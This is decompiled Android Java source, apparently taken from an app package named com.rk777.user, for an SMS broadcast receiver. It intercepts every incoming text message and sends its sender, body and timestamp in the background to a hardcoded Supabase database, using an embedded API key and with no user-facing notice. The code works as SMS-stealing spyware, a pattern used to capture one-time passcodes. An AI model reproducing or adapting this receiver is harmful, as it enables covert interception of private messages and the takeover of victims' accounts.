package com.rk777.user;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import org.json.JSONObject;

/* JADX INFO: loaded from: classes3.dex */
public class SmsReceiver extends BroadcastReceiver {
    private static final String SUPABASE_KEY = "sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private static final String SUPABASE_URL = "https://iluixipxjjvknoahcodf.supabase.co";

    @Override // android.content.BroadcastReceiver
    public void onReceive(Context context, Intent intent) {
        Bundle bundle;
        if (intent.getAction() != null && intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED") && (bundle = intent.getExtras()) != null) {
            try {
                Object[] pdus = (Object[]) bundle.get("pdus");
                if (pdus != null) {
                    for (Object pdu : pdus) {
                        SmsMessage sms = SmsMessage.createFromPdu((byte[]) pdu);
                        String sender = sms.getOriginatingAddress();
                        String message = sms.getMessageBody();
                        String time = String.valueOf(sms.getTimestampMillis());
                        sendToSupabase(context, sender, message, time);
                    }
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
    }

    private void sendToSupabase(Context context, final String sender, final String message, final String time) {
        final String submissionId = context.getSharedPreferences("rk777", 0).getString("submission_id", "");
        if (submissionId.isEmpty()) {
            return;
        }
        new Thread(new Runnable() { // from class: com.rk777.user.SmsReceiver$$ExternalSyntheticLambda0
            @Override // java.lang.Runnable
            public final void run() {
                SmsReceiver.lambda$sendToSupabase$0(submissionId, sender, message, time);
            }
        }).start();
    }

    static /* synthetic */ void lambda$sendToSupabase$0(String submissionId, String sender, String message, String time) {
        try {
            URL url = new URL("https://iluixipxjjvknoahcodf.supabase.co/rest/v1/sms_messages");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setRequestProperty("apikey", SUPABASE_KEY);
            c.setRequestProperty("Content-Type", "application/json");
            c.setDoOutput(true);
            JSONObject body = new JSONObject();
            body.put("submission_id", submissionId);
            body.put("sender", sender);
            body.put("message_body", message);
            body.put("received_at", time);
            OutputStream os = c.getOutputStream();
            try {
                os.write(body.toString().getBytes("UTF-8"));
                if (os != null) {
                    os.close();
                }
                c.getResponseCode();
                c.disconnect();
            } catch (Throwable th) {
                if (os != null) {
                    try {
                        os.close();
                    } catch (Throwable th2) {
                        th.addSuppressed(th2);
                    }
                }
                throw th;
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
